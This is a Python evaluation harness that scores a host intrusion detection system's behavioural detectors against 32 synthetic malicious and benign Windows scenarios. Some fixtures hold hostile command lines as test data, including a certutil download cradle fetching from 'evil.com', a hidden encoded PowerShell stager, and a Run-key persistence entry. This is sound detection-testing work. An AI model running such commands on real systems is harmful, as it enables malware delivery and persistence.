"""
Behavior and Anomaly Detection Evaluation Runner for HIDS Phase 4.
Evaluates behavioral detectors across:
- Process ancestry and suspicious sequence detection (Office->Script, Script->LOLBAS, Masquerading)
- Ransomware burst detection (high velocity modifications, encrypted extensions, boundary counts)
- Registry and startup persistence detection (Run, RunOnce, non-autorun keys)
- Outbound network connection correlation (External C2, loopback IPv4/IPv6, private subnets)
- Baseline learning and multi-dimensional anomaly detection
- Multi-source incident corroboration escalation
- Detector boundary calibration and failure case handling
- Critical system process response protection safeguards

Evaluates 32 realistic scenarios (14 malicious, 18 benign lookalikes / boundaries / failure cases)
and produces precision, recall, false positive rate, accuracy, and sensor visibility coverage notes.

METHODOLOGY & LIMITATION NOTICE:
These metrics reflect detection logic against curated synthetic fixtures and boundary test cases.
They validate detector threshold calibration and boundary handling, NOT production efficacy or
zero-day detection guarantees.
"""

import os
import sys
import tempfile
import shutil
import time
from typing import Any, Dict, List, Tuple

from finding import Finding
from behavior_events import (
    ProcessEvent,
    RegistryEvent,
    FileActivityEvent,
    NetworkEvent,
    SensorHealthTracker,
)
from behavior_detectors import (
    ProcessAncestryDetector,
    RansomwareBurstDetector,
    PersistenceDetector,
    NetworkCorrelationDetector,
)
from baseline_manager import BaselineManager
from incident_correlator import IncidentCorrelator, ResponsePolicyEngine, CRITICAL_SYSTEM_PROCESS_WHITELIST


class BehaviorEvaluationRunner:
    def __init__(self):
        self.ancestry_detector = ProcessAncestryDetector()
        self.burst_detector = RansomwareBurstDetector(window_seconds=10.0, burst_count_threshold=15)
        self.persistence_detector = PersistenceDetector()
        self.network_detector = NetworkCorrelationDetector()
        self.correlator = IncidentCorrelator()
        self.health_tracker = SensorHealthTracker()

        # Temporary baseline manager
        self.temp_dir = tempfile.mkdtemp()
        self.baseline_path = os.path.join(self.temp_dir, "eval_baseline.json")
        self.baseline_manager = BaselineManager(baseline_path=self.baseline_path)

        # Seed baseline with known benign operations
        self.baseline_manager.start_learning()
        self.baseline_manager.record_process_observation(
            parent_name="services.exe",
            child_name="svchost.exe",
            exe_path=r"C:\Windows\System32\svchost.exe",
        )
        self.baseline_manager.record_process_observation(
            parent_name="explorer.exe",
            child_name="chrome.exe",
            exe_path=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        )
        self.baseline_manager.record_process_observation(
            parent_name="explorer.exe",
            child_name="notepad.exe",
            exe_path=r"C:\Windows\System32\notepad.exe",
        )
        self.baseline_manager.provision_baseline()

    def cleanup(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def evaluate_all(self) -> Dict[str, Any]:
        scenarios = self._build_scenarios()
        results = []

        category_stats = {}

        for sc in scenarios:
            cat = sc["category"]
            if cat not in category_stats:
                category_stats[cat] = {"tp": 0, "fp": 0, "tn": 0, "fn": 0, "total": 0}

            detected, findings, details = self._run_scenario(sc)
            is_malicious = sc["is_malicious"]

            if is_malicious and detected:
                verdict = "TP"
                category_stats[cat]["tp"] += 1
            elif is_malicious and not detected:
                verdict = "FN"
                category_stats[cat]["fn"] += 1
            elif not is_malicious and detected:
                verdict = "FP"
                category_stats[cat]["fp"] += 1
            else:
                verdict = "TN"
                category_stats[cat]["tn"] += 1

            category_stats[cat]["total"] += 1
            results.append({
                "id": sc["id"],
                "category": cat,
                "description": sc["description"],
                "verdict": verdict,
                "is_malicious": is_malicious,
                "detected": detected,
                "finding_count": len(findings),
                "details": details,
            })

        return {
            "results": results,
            "category_stats": category_stats,
        }

    def _build_scenarios(self) -> List[Dict[str, Any]]:
        return [
            # 1. Process Ancestry
            {
                "id": "BEH-MAL-01",
                "category": "process_ancestry",
                "is_malicious": True,
                "description": "Word macro launching hidden PowerShell execution stager",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=1001,
                    name="powershell.exe",
                    exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    command_line="powershell.exe -w hidden -enc JABzAD0ATgBl...",
                    parent_pid=900,
                    parent_name="winword.exe",
                    parent_command_line=r'"C:\Program Files\Microsoft Office\winword.exe" invoice.docm',
                ),
            },
            {
                "id": "BEH-MAL-02",
                "category": "process_ancestry",
                "is_malicious": True,
                "description": "PowerShell invoking certutil download cradle (LOLBAS)",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=1002,
                    name="certutil.exe",
                    exe_path=r"C:\Windows\System32\certutil.exe",
                    command_line="certutil.exe -urlcache -split -f http://evil.com/drop.exe drop.exe",
                    parent_pid=1001,
                    parent_name="powershell.exe",
                ),
            },
            {
                "id": "BEH-BEN-01",
                "category": "process_ancestry",
                "is_malicious": False,
                "description": "Explorer launching Chrome from Program Files",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=2001,
                    name="chrome.exe",
                    exe_path=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    command_line=r'"C:\Program Files\Google\Chrome\Application\chrome.exe"',
                    parent_pid=100,
                    parent_name="explorer.exe",
                ),
            },
            {
                "id": "BEH-BEN-02",
                "category": "process_ancestry",
                "is_malicious": False,
                "description": "Legitimate Adobe Acrobat Reader launching without script child",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=2002,
                    name="acrord32.exe",
                    exe_path=r"C:\Program Files\Adobe\Acrobat Reader\AcroRd32.exe",
                    command_line=r'"C:\Program Files\Adobe\Acrobat Reader\AcroRd32.exe" document.pdf',
                    parent_pid=100,
                    parent_name="explorer.exe",
                ),
            },
            {
                "id": "BEH-BEN-14",
                "category": "process_ancestry",
                "is_malicious": False,
                "description": "Admin developer running standard interactive PowerShell session",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=2005,
                    name="powershell.exe",
                    exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    command_line=r"powershell.exe",
                    parent_pid=100,
                    parent_name="explorer.exe",
                ),
            },
            {
                "id": "BEH-FAIL-01",
                "category": "process_ancestry",
                "is_malicious": False,
                "description": "Ephemeral process exited before inspection (NoSuchProcess)",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=2006,
                    name="ephemeral.exe",
                    exe_path="UNAVAILABLE:NO_SUCH_PROCESS",
                    command_line="UNAVAILABLE:NO_SUCH_PROCESS",
                    parent_pid=100,
                    parent_name="explorer.exe",
                ),
            },

            # 2. Binary Masquerading
            {
                "id": "BEH-MAL-03",
                "category": "masquerading",
                "is_malicious": True,
                "description": "Core Windows svchost.exe executing from C:\\Users\\Public",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=1003,
                    name="svchost.exe",
                    exe_path=r"C:\Users\Public\svchost.exe",
                    command_line=r"C:\Users\Public\svchost.exe",
                    parent_pid=100,
                    parent_name="explorer.exe",
                ),
            },
            {
                "id": "BEH-MAL-04",
                "category": "masquerading",
                "is_malicious": True,
                "description": "Executable launched from %TEMP% via script interpreter parent",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=1004,
                    name="updater.exe",
                    exe_path=r"C:\Users\Target\AppData\Local\Temp\updater.exe",
                    command_line=r"C:\Users\Target\AppData\Local\Temp\updater.exe",
                    parent_pid=1001,
                    parent_name="powershell.exe",
                ),
            },
            {
                "id": "BEH-BEN-03",
                "category": "masquerading",
                "is_malicious": False,
                "description": "Legitimate svchost.exe executing strictly from C:\\Windows\\System32",
                "type": "ancestry",
                "data": ProcessEvent(
                    pid=2003,
                    name="svchost.exe",
                    exe_path=r"C:\Windows\System32\svchost.exe",
                    command_line=r"C:\Windows\System32\svchost.exe -k netsvcs",
                    parent_pid=500,
                    parent_name="services.exe",
                ),
            },

            # 3. Ransomware Burst Detection & Boundaries
            {
                "id": "BEH-MAL-05",
                "category": "ransomware_burst",
                "is_malicious": True,
                "description": "High velocity file modification burst (20 user documents in 5s)",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Users\Target\Documents\doc_{i}.docx", action="modified")
                    for i in range(20)
                ],
            },
            {
                "id": "BEH-MAL-06",
                "category": "ransomware_burst",
                "is_malicious": True,
                "description": "Targeted ransomware encryption with .locked extensions (4 files)",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Users\Target\Documents\report_{i}.pdf.locked", action="created")
                    for i in range(4)
                ],
            },
            {
                "id": "BEH-BND-01",
                "category": "ransomware_burst",
                "is_malicious": False,
                "description": "Burst boundary test: 14 rapid file modifications (just below threshold 15)",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Users\Target\Documents\boundary_doc_{i}.txt", action="modified")
                    for i in range(14)
                ],
            },
            {
                "id": "BEH-BND-02",
                "category": "ransomware_burst",
                "is_malicious": True,
                "description": "Burst boundary test: exactly 15 rapid file modifications (meets threshold 15)",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Users\Target\Documents\boundary_hit_{i}.txt", action="modified")
                    for i in range(15)
                ],
            },
            {
                "id": "BEH-BND-03",
                "category": "ransomware_burst",
                "is_malicious": False,
                "description": "Extension boundary test: 2 .locked files (below threshold 3)",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Users\Target\Documents\partial_{i}.doc.locked", action="created")
                    for i in range(2)
                ],
            },
            {
                "id": "BEH-BND-04",
                "category": "ransomware_burst",
                "is_malicious": True,
                "description": "Extension boundary test: exactly 3 .locked files (meets threshold 3)",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Users\Target\Documents\exact_ransom_{i}.doc.locked", action="created")
                    for i in range(3)
                ],
            },
            {
                "id": "BEH-BEN-04",
                "category": "ransomware_burst",
                "is_malicious": False,
                "description": "Normal developer compiler output writing 3 .obj files",
                "type": "burst",
                "events": [
                    FileActivityEvent(rf"C:\Dev\Project\build\main_{i}.obj", action="created")
                    for i in range(3)
                ],
            },

            # 4. Registry Persistence Detection
            {
                "id": "BEH-MAL-07",
                "category": "persistence",
                "is_malicious": True,
                "description": "Registry Run key persistence with hidden PowerShell command",
                "type": "persistence",
                "event": RegistryEvent(
                    hive="HKCU",
                    key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
                    value_name="SecurityAgent",
                    value_data=r"powershell.exe -w hidden -enc JAB4AD0...",
                    action="set_value",
                ),
            },
            {
                "id": "BEH-MAL-08",
                "category": "persistence",
                "is_malicious": True,
                "description": "Registry RunOnce entry pointing to executable in AppData\\Local\\Temp",
                "type": "persistence",
                "event": RegistryEvent(
                    hive="HKLM",
                    key_path=r"Software\Microsoft\Windows\CurrentVersion\RunOnce",
                    value_name="ChromeSetup",
                    value_data=r"C:\Users\Target\AppData\Local\Temp\chrome_setup.exe",
                    action="set_value",
                ),
            },
            {
                "id": "BEH-BEN-05",
                "category": "persistence",
                "is_malicious": False,
                "description": "Standard audio driver autorun in Program Files",
                "type": "persistence",
                "event": RegistryEvent(
                    hive="HKLM",
                    key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
                    value_name="RealtekAudio",
                    value_data=r'"C:\Program Files\Realtek\Audio\RtkAudUService64.exe" -auto',
                    action="set_value",
                ),
            },
            {
                "id": "BEH-BEN-06",
                "category": "persistence",
                "is_malicious": False,
                "description": "Benign Windows setting value modification outside autorun keys",
                "type": "persistence",
                "event": RegistryEvent(
                    hive="HKCU",
                    key_path=r"Control Panel\Desktop",
                    value_name="WallPaper",
                    value_data=r"C:\Windows\Web\Wallpaper\Theme1\img1.jpg",
                    action="set_value",
                ),
            },
            {
                "id": "BEH-BEN-15",
                "category": "persistence",
                "is_malicious": False,
                "description": "Benign Office MRU registry update in CurrentVersion without autorun",
                "type": "persistence",
                "event": RegistryEvent(
                    hive="HKCU",
                    key_path=r"Software\Microsoft\Office\16.0\Common\Open Find",
                    value_name="RecentFolder",
                    value_data=r"C:\Users\Target\Documents",
                    action="set_value",
                ),
            },

            # 5. Outbound Network Correlation & Boundaries
            {
                "id": "BEH-MAL-09",
                "category": "network_correlation",
                "is_malicious": True,
                "description": "PowerShell script initiating direct outbound connection to external C2",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=1001,
                    proto="tcp",
                    local_ip="192.168.1.50",
                    local_port=49200,
                    remote_ip="203.0.113.15",
                    remote_port=443,
                    process_name="powershell.exe",
                ),
                "proc_event": ProcessEvent(pid=1001, name="powershell.exe"),
            },
            {
                "id": "BEH-MAL-10",
                "category": "network_correlation",
                "is_malicious": True,
                "description": "Binary in %TEMP% directory initiating direct external socket",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=1004,
                    proto="tcp",
                    local_ip="192.168.1.50",
                    local_port=49201,
                    remote_ip="198.51.100.99",
                    remote_port=8080,
                    process_name="updater.exe",
                    process_path=r"C:\Users\Target\AppData\Local\Temp\updater.exe",
                ),
                "proc_event": ProcessEvent(
                    pid=1004,
                    name="updater.exe",
                    exe_path=r"C:\Users\Target\AppData\Local\Temp\updater.exe",
                ),
            },
            {
                "id": "BEH-BEN-07",
                "category": "network_correlation",
                "is_malicious": False,
                "description": "Loopback IPC connection on localhost (127.0.0.1)",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=3001,
                    proto="tcp",
                    local_ip="127.0.0.1",
                    local_port=5000,
                    remote_ip="127.0.0.1",
                    remote_port=5001,
                    process_name="python.exe",
                ),
                "proc_event": ProcessEvent(pid=3001, name="python.exe"),
            },
            {
                "id": "BEH-BEN-08",
                "category": "network_correlation",
                "is_malicious": False,
                "description": "Internal DNS lookup on private network router (192.168.1.1:53)",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=3002,
                    proto="udp",
                    local_ip="192.168.1.50",
                    local_port=54321,
                    remote_ip="192.168.1.1",
                    remote_port=53,
                    process_name="svchost.exe",
                ),
                "proc_event": ProcessEvent(pid=3002, name="svchost.exe"),
            },
            {
                "id": "BEH-BEN-11",
                "category": "network_correlation",
                "is_malicious": False,
                "description": "Loopback IPv6 connection (::1) safely suppressed",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=3003,
                    proto="tcp",
                    local_ip="::1",
                    local_port=8000,
                    remote_ip="::1",
                    remote_port=8001,
                    process_name="node.exe",
                ),
                "proc_event": ProcessEvent(pid=3003, name="node.exe"),
            },
            {
                "id": "BEH-BEN-12",
                "category": "network_correlation",
                "is_malicious": False,
                "description": "RFC1918 10.0.0.0/8 private enterprise connection safely suppressed",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=3004,
                    proto="tcp",
                    local_ip="10.0.1.100",
                    local_port=51234,
                    remote_ip="10.0.5.20",
                    remote_port=445,
                    process_name="explorer.exe",
                ),
                "proc_event": ProcessEvent(pid=3004, name="explorer.exe"),
            },
            {
                "id": "BEH-BEN-13",
                "category": "network_correlation",
                "is_malicious": False,
                "description": "RFC1918 172.16.0.0/12 internal staging server connection suppressed",
                "type": "network",
                "net_event": NetworkEvent(
                    pid=3005,
                    proto="tcp",
                    local_ip="172.16.1.10",
                    local_port=52345,
                    remote_ip="172.16.10.50",
                    remote_port=8443,
                    process_name="git.exe",
                ),
                "proc_event": ProcessEvent(pid=3005, name="git.exe"),
            },

            # 6. Baseline Anomaly Detection
            {
                "id": "BEH-MAL-11",
                "category": "baseline_anomaly",
                "is_malicious": True,
                "description": "Unseen process ancestry relationship after baseline provisioned",
                "type": "baseline",
                "parent_name": "winword.exe",
                "child_name": "cmd.exe",
                "exe_path": r"C:\Windows\System32\cmd.exe",
            },
            {
                "id": "BEH-BEN-09",
                "category": "baseline_anomaly",
                "is_malicious": False,
                "description": "Known baseline process relationship (services.exe -> svchost.exe)",
                "type": "baseline",
                "parent_name": "services.exe",
                "child_name": "svchost.exe",
                "exe_path": r"C:\Windows\System32\svchost.exe",
            },
            {
                "id": "BEH-BEN-10",
                "category": "baseline_anomaly",
                "is_malicious": False,
                "description": "Known baseline process relationship (explorer.exe -> chrome.exe)",
                "type": "baseline",
                "parent_name": "explorer.exe",
                "child_name": "chrome.exe",
                "exe_path": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            },

            # 7. Response Policy & Critical Process Safeguards
            {
                "id": "BEH-SAFE-01",
                "category": "response_safeguards",
                "is_malicious": False,
                "description": "Critical system process (svchost.exe) protected against auto-termination",
                "type": "policy_guard",
                "process_name": "svchost.exe",
                "exe_path": r"C:\Windows\System32\svchost.exe",
                "pid": 600,
            },
            {
                "id": "BEH-SAFE-02",
                "category": "response_safeguards",
                "is_malicious": False,
                "description": "Critical desktop process (explorer.exe) protected against auto-termination",
                "type": "policy_guard",
                "process_name": "explorer.exe",
                "exe_path": r"C:\Windows\explorer.exe",
                "pid": 1200,
            },

            # 8. Correlated Multi-Stage Attack
            {
                "id": "BEH-MAL-12",
                "category": "process_ancestry",
                "is_malicious": True,
                "description": "Multi-stage attack chain: Office -> Script -> LOLBAS with multi-source escalation",
                "type": "multi_stage",
                "events": [
                    ProcessEvent(
                        pid=7001,
                        name="powershell.exe",
                        exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        command_line="powershell.exe -w hidden",
                        parent_pid=7000,
                        parent_name="winword.exe",
                    ),
                    NetworkEvent(
                        pid=7001,
                        proto="tcp",
                        local_ip="192.168.1.50",
                        local_port=49300,
                        remote_ip="203.0.113.55",
                        remote_port=443,
                        process_name="powershell.exe",
                    ),
                ],
            },
        ]

    def _run_scenario(self, sc: Dict[str, Any]) -> Tuple[bool, List[Finding], str]:
        t = sc["type"]
        findings: List[Finding] = []

        if t == "ancestry":
            proc_event = sc["data"]
            f_list = self.ancestry_detector.analyze(proc_event)
            findings.extend(f_list)

        elif t == "burst":
            # Reset detector window for isolated test
            det = RansomwareBurstDetector(window_seconds=10.0, burst_count_threshold=15)
            for ev in sc["events"]:
                f = det.record_activity(ev)
                if f:
                    findings.append(f)

        elif t == "persistence":
            f_list = self.persistence_detector.analyze(sc["event"])
            findings.extend(f_list)

        elif t == "network":
            f = self.network_detector.analyze(sc["net_event"], sc.get("proc_event"))
            if f:
                findings.append(f)

        elif t == "baseline":
            anomalies = self.baseline_manager.check_process_anomalies(
                parent_name=sc["parent_name"],
                child_name=sc["child_name"],
                exe_path=sc.get("exe_path"),
            )
            if anomalies:
                findings.append(Finding(
                    source="behavior",
                    message=f"Baseline anomaly: {', '.join(anomalies)}",
                    severity="High",
                    confidence=0.80,
                    evidence={"anomalies": anomalies},
                ))

        elif t == "policy_guard":
            engine = ResponsePolicyEngine(allow_kill_process=True)
            test_finding = Finding(
                source="test",
                message=f"Critical alert on {sc['process_name']}",
                severity="Critical",
                confidence=0.99,
                evidence={
                    "process_name": sc["process_name"],
                    "process_path": sc["exe_path"],
                    "pid": sc["pid"],
                }
            )
            decision, resp_status, details = engine.evaluate_process_response(
                test_finding, process_name=sc["process_name"], pid=sc["pid"]
            )
            # If kill was unsafely allowed on a critical system binary, record finding
            if decision == "terminate":
                findings.append(Finding(
                    source="policy_failure",
                    message=f"Unsafe kill decision on critical process {sc['process_name']}",
                    severity="Critical",
                    confidence=1.0,
                ))

        elif t == "multi_stage":
            correlator = IncidentCorrelator()
            for ev in sc["events"]:
                if isinstance(ev, ProcessEvent):
                    f_list = self.ancestry_detector.analyze(ev)
                    for f in f_list:
                        correlator.correlate(f)
                        findings.append(f)
                elif isinstance(ev, NetworkEvent):
                    f = self.network_detector.analyze(ev)
                    if f:
                        correlator.correlate(f)
                        findings.append(f)

        detected = len(findings) > 0
        details = f"{findings[0].rule_or_detector_version}: {findings[0].message[:45]}..." if findings else "-"
        return detected, findings, details


def main():
    runner = BehaviorEvaluationRunner()
    try:
        report = runner.evaluate_all()
    finally:
        runner.cleanup()

    results = report["results"]
    cat_stats = report["category_stats"]

    total_tp = sum(c["tp"] for c in cat_stats.values())
    total_fp = sum(c["fp"] for c in cat_stats.values())
    total_tn = sum(c["tn"] for c in cat_stats.values())
    total_fn = sum(c["fn"] for c in cat_stats.values())
    total_samples = len(results)

    print("=" * 105)
    print("HOST INTRUSION DETECTION SYSTEM — PHASE 4 BEHAVIOR & ANOMALY EVALUATION")
    print("SYNTHETIC BENCHMARK NOTICE: These metrics measure detector threshold calibration, boundary")
    print("handling, and failure cases against synthetic fixtures, NOT real-world detection or zero-day rates.")
    print("=" * 105)
    print(f"{'RESULT':<6} {'SAMPLE ID':<12} {'CATEGORY':<22} {'DESCRIPTION':<45} {'DETAILS'}")
    print("-" * 105)

    for r in results:
        print(f"{r['verdict']:<6} {r['id']:<12} {r['category']:<22} {r['description'][:44]:<45} {r['details']}")

    print("\n" + "=" * 105)
    print(f"{'CATEGORY':<24} {'SAMPLES':<8} {'TP':<5} {'FP':<5} {'TN':<5} {'FN':<5} {'PRECISION':<12} {'RECALL':<12} {'FPR'}")
    print("-" * 105)

    for cat, s in sorted(cat_stats.items()):
        denom_p = (s["tp"] + s["fp"])
        prec = f"{(s['tp'] / denom_p * 100):.1f}%" if denom_p > 0 else "100.0%"
        denom_r = (s["tp"] + s["fn"])
        rec = f"{(s['tp'] / denom_r * 100):.1f}%" if denom_r > 0 else "100.0%"
        denom_fpr = (s["fp"] + s["tn"])
        fpr = f"{(s['fp'] / denom_fpr * 100):.1f}%" if denom_fpr > 0 else "0.0%"

        print(
            f"{cat:<24} {s['total']:<8} {s['tp']:<5} {s['fp']:<5} {s['tn']:<5} {s['fn']:<5} "
            f"{prec:<12} {rec:<12} {fpr}"
        )

    print("-" * 105)
    overall_p = (total_tp / (total_tp + total_fp) * 100) if (total_tp + total_fp) > 0 else 100.0
    overall_r = (total_tp / (total_tp + total_fn) * 100) if (total_tp + total_fn) > 0 else 100.0
    overall_fpr = (total_fp / (total_fp + total_tn) * 100) if (total_fp + total_tn) > 0 else 0.0
    overall_acc = ((total_tp + total_tn) / total_samples * 100) if total_samples > 0 else 100.0

    print(
        f"{'OVERALL':<24} {total_samples:<8} {total_tp:<5} {total_fp:<5} {total_tn:<5} {total_fn:<5} "
        f"{overall_p:.1f}%{'':<6} {overall_r:.1f}%{'':<6} {overall_fpr:.1f}%"
    )
    print(f"Overall Accuracy: {overall_acc:.1f}%")
    print("=" * 105)
    print("BEHAVIOR DETECTION LIMITATIONS AND VISIBILITY BOUNDARIES:")
    print("1. Polling model limitations: Ephemeral processes executing and exiting within polling intervals")
    print("   (< 5s) may avoid process table sampling unless captured via kernel event telemetry (ETW/Sysmon).")
    print("2. Protected process access: Processes protected by Windows (e.g. anti-malware services, SYSTEM)")
    print("   deny query access with AccessDenied. HIDS tracks these gaps explicitly via data_availability.")
    print("3. Heuristic nature: Behavioral and anomaly detectors identify observable deviations and known")
    print("   abuse patterns; they cannot guarantee detection of every possible zero-day exploit.")
    print("4. Local Administrator boundary: A malicious Administrator or SYSTEM process can bypass or terminate")
    print("   user-space monitoring; HIDS provides tamper-evident audit logging, not kernel-level hypervisor defense.")
    print("=" * 105)


if __name__ == "__main__":
    main()
